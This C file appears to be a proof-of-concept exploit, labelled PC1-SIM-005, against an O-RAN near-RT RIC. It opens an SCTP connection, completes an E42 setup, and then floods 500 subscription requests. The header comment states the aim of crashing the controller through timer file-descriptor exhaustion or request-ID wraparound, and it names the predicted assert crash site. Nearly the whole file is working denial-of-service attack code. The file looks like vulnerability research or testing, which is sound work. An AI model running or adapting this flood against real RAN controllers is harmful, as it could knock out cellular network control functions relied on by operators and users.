/* PoC: Subscription Flood Crash (PC1-SIM-005)
 *
 * Floods E42 subscription requests to crash the RIC via timer fd exhaustion
 * or req_id uint16_t wrap causing duplicate bimap keys.
 * Predicted crash site: near_ric.c:274 (consume_fd assert).
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <errno.h>

#include "E2AP-PDU.h"
#include "InitiatingMessage.h"
#include "SuccessfulOutcome.h"
#include "ProtocolIE-Field.h"
#include "RANfunction-Item.h"
#include "E42setupRequest.h"
#include "E42setupResponse.h"
#include "E42RICsubscriptionRequest.h"
#include "XAPP-ID.h"
#include "GlobalE2node-ID.h"
#include "GlobalE2node-gNB-ID.h"
#include "RICsubscriptionDetails.h"
#include "RICaction-ToBeSetup-Item.h"

#define TARGET_IP   "127.0.0.1"
#define TARGET_PORT 36422
#define E2AP_PPID   18
#define NUM_SUBS    500

static int sctp_fd = -1;

static int send_pdu(E2AP_PDU_t *pdu)
{
    uint8_t buf[8192];
    asn_enc_rval_t er = asn_encode_to_buffer(
        NULL, ATS_ALIGNED_BASIC_PER, &asn_DEF_E2AP_PDU, pdu, buf, sizeof(buf));
    if (er.encoded < 0) return -1;
    int ret = sctp_sendmsg(sctp_fd, buf, (size_t)er.encoded,
                           NULL, 0, htonl(E2AP_PPID), 0, 0, 0, 0);
    return ret > 0 ? 0 : -1;
}

static int send_e42_setup(void)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 14;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42setupRequest;

    E42setupRequest_t *req = &im->value.choice.E42setupRequest;
    E42setupRequestIEs_t *ie_rf = calloc(1, sizeof(*ie_rf));
    ie_rf->id = 10; ie_rf->criticality = 0;
    ie_rf->value.present = E42setupRequestIEs__value_PR_RANfunctions_List;

    RANfunction_ItemIEs_t *rf = calloc(1, sizeof(*rf));
    rf->id = 8; rf->criticality = 0;
    rf->value.present = RANfunction_ItemIEs__value_PR_RANfunction_Item;
    rf->value.choice.RANfunction_Item.ranFunctionID = 148;
    rf->value.choice.RANfunction_Item.ranFunctionRevision = 0;
    const char *oid = "1.3.6.1.4.1.53148.1.2.2.2";
    rf->value.choice.RANfunction_Item.ranFunctionOID.buf = (uint8_t *)strdup(oid);
    rf->value.choice.RANfunction_Item.ranFunctionOID.size = strlen(oid);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf = calloc(1, 1);
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.buf[0] = 0;
    rf->value.choice.RANfunction_Item.ranFunctionDefinition.size = 1;
    ASN_SEQUENCE_ADD(&ie_rf->value.choice.RANfunctions_List.list, rf);
    ASN_SEQUENCE_ADD(&req->protocolIEs.list, ie_rf);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret;
}

static long recv_xapp_id(void)
{
    uint8_t rbuf[8192];
    struct sctp_sndrcvinfo sinfo;
    int flags = 0;
    int rlen = sctp_recvmsg(sctp_fd, rbuf, sizeof(rbuf), NULL, NULL, &sinfo, &flags);
    if (rlen <= 0) return -1;
    E2AP_PDU_t *pdu = NULL;
    asn_dec_rval_t rv = asn_decode(NULL, ATS_ALIGNED_BASIC_PER,
                                    &asn_DEF_E2AP_PDU, (void **)&pdu, rbuf, rlen);
    if (rv.code != RC_OK || pdu == NULL) return -1;
    if (pdu->present != E2AP_PDU_PR_successfulOutcome) {
        ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
        return -1;
    }
    SuccessfulOutcome_t *so = pdu->choice.successfulOutcome;
    E42setupResponse_t *resp = &so->value.choice.E42setupResponse;
    long xid = -1;
    for (int i = 0; i < resp->protocolIEs.list.count; i++) {
        E42setupResponseIEs_t *ie = (E42setupResponseIEs_t *)resp->protocolIEs.list.array[i];
        if (ie->id == 62) { xid = ie->value.choice.XAPP_ID; break; }
    }
    ASN_STRUCT_FREE(asn_DEF_E2AP_PDU, pdu);
    return xid;
}

static int send_e42_subscribe(long xapp_id, int req_id)
{
    E2AP_PDU_t pdu;
    memset(&pdu, 0, sizeof(pdu));
    pdu.present = E2AP_PDU_PR_initiatingMessage;
    pdu.choice.initiatingMessage = calloc(1, sizeof(InitiatingMessage_t));
    InitiatingMessage_t *im = pdu.choice.initiatingMessage;
    im->procedureCode = 15;
    im->criticality = 0;
    im->value.present = InitiatingMessage__value_PR_E42RICsubscriptionRequest;
    E42RICsubscriptionRequest_t *out = &im->value.choice.E42RICsubscriptionRequest;

    /* IE: XAPP-ID */
    E42RICsubscriptionRequest_IEs_t *ie_xapp = calloc(1, sizeof(*ie_xapp));
    ie_xapp->id = 62; ie_xapp->criticality = 0;
    ie_xapp->value.present = E42RICsubscriptionRequest_IEs__value_PR_XAPP_ID;
    ie_xapp->value.choice.XAPP_ID = xapp_id;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_xapp);

    /* IE: GlobalE2node-ID (emulator agent PLMN=50501) */
    E42RICsubscriptionRequest_IEs_t *ie_node = calloc(1, sizeof(*ie_node));
    ie_node->id = 3; ie_node->criticality = 0;
    ie_node->value.present = E42RICsubscriptionRequest_IEs__value_PR_GlobalE2node_ID;
    GlobalE2node_ID_t *gid = &ie_node->value.choice.GlobalE2node_ID;
    gid->present = GlobalE2node_ID_PR_gNB;
    gid->choice.gNB = calloc(1, sizeof(GlobalE2node_gNB_ID_t));
    gid->choice.gNB->global_gNB_ID.plmn_id.buf = calloc(3, 1);
    gid->choice.gNB->global_gNB_ID.plmn_id.size = 3;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[0] = 0x05;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[1] = 0xf5;
    gid->choice.gNB->global_gNB_ID.plmn_id.buf[2] = 0x01;
    gid->choice.gNB->global_gNB_ID.gnb_id.present = GNB_ID_Choice_PR_gnb_ID;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf = calloc(4, 1);
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.size = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.bits_unused = 4;
    gid->choice.gNB->global_gNB_ID.gnb_id.choice.gnb_ID.buf[3] = 0x10;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_node);

    /* IE: RICrequestID */
    E42RICsubscriptionRequest_IEs_t *ie_ric = calloc(1, sizeof(*ie_ric));
    ie_ric->id = 29; ie_ric->criticality = 0;
    ie_ric->value.present = E42RICsubscriptionRequest_IEs__value_PR_RICrequestID;
    ie_ric->value.choice.RICrequestID.ricRequestorID = req_id;
    ie_ric->value.choice.RICrequestID.ricInstanceID = 0;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ric);

    /* IE: RANfunctionID */
    E42RICsubscriptionRequest_IEs_t *ie_ran = calloc(1, sizeof(*ie_ran));
    ie_ran->id = 5; ie_ran->criticality = 0;
    ie_ran->value.present = E42RICsubscriptionRequest_IEs__value_PR_RANfunctionID;
    ie_ran->value.choice.RANfunctionID = 148;
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_ran);

    /* IE: RICsubscriptionDetails */
    E42RICsubscriptionRequest_IEs_t *ie_det = calloc(1, sizeof(*ie_det));
    ie_det->id = 30; ie_det->criticality = 0;
    ie_det->value.present = E42RICsubscriptionRequest_IEs__value_PR_RICsubscriptionDetails;
    ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.buf = calloc(1, 1);
    ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.buf[0] = 0x00;
    ie_det->value.choice.RICsubscriptionDetails.ricEventTriggerDefinition.size = 1;
    RICaction_ToBeSetup_ItemIEs_t *act = calloc(1, sizeof(*act));
    act->id = 19; act->criticality = 0;
    act->value.present = RICaction_ToBeSetup_ItemIEs__value_PR_RICaction_ToBeSetup_Item;
    act->value.choice.RICaction_ToBeSetup_Item.ricActionID = 0;
    act->value.choice.RICaction_ToBeSetup_Item.ricActionType = 0;
    ASN_SEQUENCE_ADD(&ie_det->value.choice.RICsubscriptionDetails.ricAction_ToBeSetup_List.list, act);
    ASN_SEQUENCE_ADD(&out->protocolIEs.list, ie_det);

    int ret = send_pdu(&pdu);
    ASN_STRUCT_FREE_CONTENTS_ONLY(asn_DEF_E2AP_PDU, &pdu);
    return ret;
}

int main(void)
{
    setbuf(stdout, NULL);
    printf("[poc] PC1-SIM-005: Subscription flood crash via timer fd / req_id wrap\n");

    struct sockaddr_in addr;
    sctp_fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (sctp_fd < 0) { perror("socket"); return 1; }
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(TARGET_PORT);
    inet_pton(AF_INET, TARGET_IP, &addr.sin_addr);
    if (connect(sctp_fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(sctp_fd); return 1;
    }
    printf("[poc] Connected to iApp.\n");

    if (send_e42_setup() < 0) { close(sctp_fd); return 1; }
    usleep(2000000);
    long xid = recv_xapp_id();
    if (xid < 0) { printf("[poc] No xapp_id.\n"); close(sctp_fd); return 1; }
    printf("[poc] xapp_id = %ld\n", xid);

    printf("[poc] Flooding %d subscription requests...\n", NUM_SUBS);
    int sent = 0;
    for (int i = 0; i < NUM_SUBS; i++) {
        if (send_e42_subscribe(xid, i) < 0) {
            printf("[poc] Send failed at sub %d (RIC may have crashed).\n", i);
            break;
        }
        sent++;
        if (i % 100 == 0 && i > 0)
            printf("[poc] Sent %d subscriptions...\n", sent);
    }
    printf("[poc] Sent %d subscriptions total. Waiting for timers to fire...\n", sent);
    usleep(5000000);
    printf("[poc] Done. Sent %d subscription requests.\n", sent);
    close(sctp_fd);
    return 0;
}
